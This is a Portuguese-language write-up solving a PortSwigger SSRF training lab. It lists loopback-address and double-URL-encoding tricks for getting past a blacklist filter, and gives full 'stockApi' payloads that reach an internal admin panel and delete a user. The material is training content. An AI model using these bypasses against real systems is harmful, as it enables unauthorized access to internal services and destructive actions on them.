# Lab 03 — SSRF with blacklist-based input filter

**Nível:** Practitioner
**URL:** https://portswigger.net/web-security/ssrf/lab-ssrf-with-blacklist-filter
**Categoria:** SSRF

## Objetivo
Contornar filtro que bloqueia as strings `localhost`, `127.0.0.1` e `/admin` para deletar o usuário `carlos`.

## Vulnerabilidade
Filtros de blacklist são inerentemente incompletos — não conseguem bloquear todas as representações equivalentes de um endereço IP ou caminho. A diversidade de representações válidas do loopback e as técnicas de encoding permitem contornar verificações baseadas em correspondência de strings.

## Passos para resolver
1. Confirmar que `stockApi=http://localhost/admin` é bloqueado.
2. Testar representações alternativas de `localhost`/`127.0.0.1`.
3. Testar encodings alternativos de `/admin`.
4. Combinar bypass de IP + bypass de caminho para a ação final.

## Payload

**Bypasses disponíveis para `localhost`:**
- `127.1` — forma abreviada válida
- `2130706433` — representação decimal de 127.0.0.1
- `017700000001` — representação octal
- `[::1]` — IPv6 loopback
- Domínio que resolve para 127.0.0.1

**Bypass para `/admin` (codificação URL dupla):**
- `%61%64%6d%69%6e` = `admin` em URL encoding simples (pode ser bloqueado)
- `%25%36%31%25%36%34%25%36%64%25%36%39%25%36%65` = double encoding

**Payload completo:**
```
stockApi=http://127.1/%25%36%31%25%36%34%25%36%64%25%36%39%25%36%65/delete?username=carlos
```

**Alternativa com maiúsculas:**
```
stockApi=http://127.1/ADMIN/delete?username=carlos
```

## Por que funciona
`127.1` é uma forma abreviada de IPv4 válida que muitos sistemas operacionais resolvem como `127.0.0.1`. O filtro procura pela string literal `127.0.0.1` e `localhost`, mas não conhece `127.1`. Para o caminho `/admin`, o double URL encoding faz o filtro ver `%2561%2564...` (não reconhece como "admin"), mas o servidor decodifica duas vezes ao processar a URL, chegando em `/admin` real.
